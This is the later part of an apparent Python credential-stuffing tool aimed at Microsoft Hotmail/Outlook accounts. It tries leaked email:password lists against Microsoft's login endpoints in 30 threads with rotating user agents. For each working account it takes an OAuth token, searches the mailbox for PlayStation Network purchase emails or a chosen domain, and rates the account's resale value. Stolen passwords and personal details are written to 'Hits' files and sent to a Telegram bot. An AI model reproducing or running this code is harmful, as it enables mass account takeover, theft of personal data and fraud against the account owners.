                    details_content = (f"═══════════════════════════════════════════════════════════════════\n"
                                      f"Email        : {email}\n"
                                      f"Password     : {password}\n"
                                      f"Name         : {profile_info['name']}\n"
                                      f"Country      : {profile_info['country']}\n"
                                      f"Birth Date   : {profile_info['birth_date']}\n"
                                      f"Online ID    : {', '.join(psn_details['online_ids']) if psn_details['online_ids'] else 'Not Found'}\n"
                                      f"Orders Count : {psn_details['orders']}\n"
                                      f"PSN Emails   : {psn_details['psn_emails_count']}\n"
                                      f"Store Count  : {psn_details['store_count']}\n"
                                      f"ID Changed   : {'YES' if psn_details['id_changed'] else 'NO'}\n"
                                      f"Region       : {psn_details['region']}\n"
                                      f"Account Rank : {psn_details['account_rank']}\n"
                                      f"═══════════════════════════════════════════════════════════════════\n"
                                      f"By {MY_SIGNATURE}")
                    
                    HotmailScanner.save_to_file(details_file, details_content, "Results/PSN", append_by=False)
                    
                    # حفظ Online IDs
                    if psn_details['online_ids']:
                        for online_id in psn_details['online_ids']:
                            id_content = (f"═══════════════════════════════════════════════════════════════════\n"
                                         f"Email        : {email}\n"
                                         f"Password     : {password}\n"
                                         f"Online ID    : {online_id}\n"
                                         f"Orders Count : {psn_details['orders']}\n"
                                         f"Name         : {profile_info['name']}\n"
                                         f"Country      : {profile_info['country']}\n"
                                         f"Account Rank : {psn_details['account_rank']}\n"
                                         f"═══════════════════════════════════════════════════════════════════\n"
                                         f"By {MY_SIGNATURE}")
                            HotmailScanner.save_to_file(f"Online_IDs_By {MY_SIGNATURE}.txt", id_content, "Results/PSN", append_by=False)
                            
                            if psn_details['account_rank'] in ["PREMIUM", "GOOD"]:
                                HotmailScanner.save_to_file(f"High_Quality_With_ID_By {MY_SIGNATURE}.txt", id_content, "Results/PSN", append_by=False)
                else:
                    telegram_message += "🎮 PlayStation Network: Not Found (No PSN emails)\n"
                    # لا نحفظ إذا لم يكن فيه إيميلات PSN
            
            elif mode == '3':  # Custom Domain Scan
                domain_results = HotmailScanner.custom_domain_scan(email, password, token, cid, custom_domain)
                
                if domain_results['found']:
                    telegram_message += f"🔍 Custom Domain Found: {custom_domain}\n"
                    telegram_message += f"   • Count: {domain_results['count']}\n"
                    
                    if domain_results['emails']:
                        emails_str = "\n".join([f"   • {email}" for email in domain_results['emails'][:5]])
                        telegram_message += f"   • Associated Emails:\n{emails_str}\n"
                    
                    safe_domain = custom_domain.replace('.', '_').replace('@', '_at_')
                    HotmailScanner.save_to_file(f"{safe_domain}_Hits_By {MY_SIGNATURE}.txt", f"{info_line}\nDomain: {custom_domain}\nCount: {domain_results['count']}", "Results/Custom", append_by=False)
                else:
                    telegram_message += f"🔍 Custom Domain: {custom_domain} Not Found\n"
            
            # حفظ الهيت العام
            HotmailScanner.save_to_file(f"All_Hits_By {MY_SIGNATURE}.txt", f"{email}:{password}", "Results", append_by=False)
            
            # إرسال إلى التلجرام
            try:
                requests.post(
                    f"https://api.telegram.org/bot{Tok}/sendMessage",
                    params={
                        "chat_id": id,
                        "text": telegram_message[:4000]
                    },
                    timeout=5
                )
            except:
                pass
                
        except Exception as e:
            with print_lock:
                print(f"{Fore.YELLOW}[!] Error in processing {email}: {e}")

    @staticmethod
    def get_access_token(email, password, code, cid, mode, custom_domain=""):
        try:
            url = "https://login.microsoftonline.com/consumers/oauth2/v2.0/token"
            data = {
                "client_id": "e9b154d0-7658-433b-bb25-6b8e0a8a7c59",
                "redirect_uri": "msauth://com.microsoft.outlooklite/fcg80qvoM1YMKJZibjBwQcDfOno%3D",
                "grant_type": "authorization_code",
                "code": code,
                "scope": "profile openid offline_access https://outlook.office.com/M365.Access"
            }
            token_res = requests.post(url, data=data).json()
            token = token_res.get("access_token")
            if token:
                threading.Thread(
                    target=HotmailScanner.process_and_save,
                    args=(email, password, token, cid, mode, custom_domain),
                    daemon=True
                ).start()
        except:
            pass

    @staticmethod
    def process(email, password, total_lines, mode, custom_domain=""):
        global good_count, bad_count, total_checked
        max_retries = 3
        retry_count = 0
        
        while retry_count < max_retries:
            try:
                headers_auth = {
                    "User-Agent": str(user_agent.generate_user_agent()),
                    "X-Requested-With": "com.microsoft.outlooklite",
                }
                params = {
                    "client_info": "1", "haschrome": "1", "login_hint": email, "mkt": "en",
                    "response_type": "code", "client_id": "e9b154d0-7658-433b-bb25-6b8e0a8a7c59",
                    "scope": "profile openid offline_access https://outlook.office.com/M365.Access",
                    "redirect_uri": "msauth://com.microsoft.outlooklite/fcg80qvoM1YMKJZibjBwQcDfOno%3D"
                }
                url_auth = f"https://login.microsoftonline.com/consumers/oauth2/v2.0/authorize?{urllib.parse.urlencode(params)}"
                
                res_auth = requests.get(url_auth, headers=headers_auth, timeout=10)
                cok = res_auth.cookies.get_dict()
                
                # Parse urlPost and PPFT using regex (handles escaped quotes)
                urlpost_match = re.search(r'urlPost":"([^"]+)"', res_auth.text)
                ppft_match = re.search(r'value=\\"([^\\]+)\\"', res_auth.text)
                if not urlpost_match or not ppft_match:
                    raise Exception('Failed to parse auth page')
                host = urlpost_match.group(1)
                ppft = ppft_match.group(1)
                ad_url = res_auth.url.split('haschrome=1')[0]

                payload = {
                    "i13": "1", "login": email, "loginfmt": email, "type": "11",
                    "LoginOptions": "1", "passwd": password, "PPFT": ppft, "PPSX": "PassportR",
                    "i19": "9960"
                }
                headers_login = {
                    "Content-Type": "application/x-www-form-urlencoded",
                    "User-Agent": str(user_agent.generate_user_agent()),
                    "Referer": f"{ad_url}haschrome=1",
                    "Cookie": f"MSPRequ={cok.get('MSPRequ')};uaid={cok.get('uaid')}; RefreshTokenSso={cok.get('RefreshTokenSso')}; MSPOK={cok.get('MSPOK')}; OParams={cok.get('OParams')};"
                }
                
                res_login = requests.post(host, data=payload, headers=headers_login, allow_redirects=False, timeout=10)
                login_cookies = res_login.cookies.get_dict()
                
                with print_lock:
                    total_checked += 1
                    if any(key in login_cookies for key in ["JSH", "JSHP", "ANON", "WLSSC"]):
                        good_count += 1
                        mode_text = "GENERAL" if mode == '1' else "PSN DETAILED" if mode == '2' else f"CUSTOM ({custom_domain})"
                        print(f'{Fore.GREEN}[+] {total_checked}/{total_lines} - HIT ({mode_text}): {email}')
                        auth_code = res_login.headers.get('Location', '').split('code=')[1].split('&')[0]
                        cid = login_cookies.get('MSPCID', '').upper()
                        
                        threading.Thread(
                            target=HotmailScanner.get_access_token,
                            args=(email, password, auth_code, cid, mode, custom_domain),
                            daemon=True
                        ).start()
                    else:
                        bad_count += 1
                        print(f'{Fore.RED}[-] {total_checked}/{total_lines} - BAD : {email}')
                break
                
            except Exception as e:
                retry_count += 1
                if retry_count >= max_retries:
                    with print_lock:
                        print(f'{Fore.YELLOW}[!] Failed after {max_retries} retries: {email}')
                continue

# Execution
try:
    with open(file_path, "r", encoding="utf-8") as f:
        lines = [line.strip() for line in f if ':' in line]

    total = len(lines)
    mode_text = "GENERAL SCAN" if mode_choice == '1' else "PSN DETAILED SCAN" if mode_choice == '2' else f"CUSTOM DOMAIN ({custom_domain})"
    print(f"\n{Fore.CYAN}🚀 Engine Started | Mode: {mode_text} | Total: {total}")
    print(f"{Fore.WHITE}--------------------------------------------------")
    
    with ThreadPoolExecutor(max_workers=30) as executor:
        futures = []
        for line in lines:
            if ':' in line:
                u, p = line.split(':', 1)
                future = executor.submit(HotmailScanner.process, u.strip(), p.strip(), total, mode_choice, custom_domain)
                futures.append(future)
        
        for future in futures:
            future.result()

except Exception as e:
    print(f"{Fore.RED}CRITICAL ERROR: {e}")
    import traceback
    traceback.print_exc()

print(f"\n{Fore.CYAN}✅ PROCESS COMPLETE")
print(f"{Fore.GREEN}✓ HITS: {good_count}")
print(f"{Fore.RED}✗ BAD: {bad_count}")
print(f"{Fore.YELLOW}📁 Results saved in:")
print(f"   • Results/PSN/ - For PSN detailed scans")
print(f"   • Results/General/ - For general scans")
if mode_choice == '3':
    print(f"   • Results/Custom/ - For {custom_domain} scans")
print(f"\n{Fore.MAGENTA}📝 Note: All files saved with 'By {MY_SIGNATURE}' in filename")


# KOLCHE FREE ABRO YLH BYE BYE 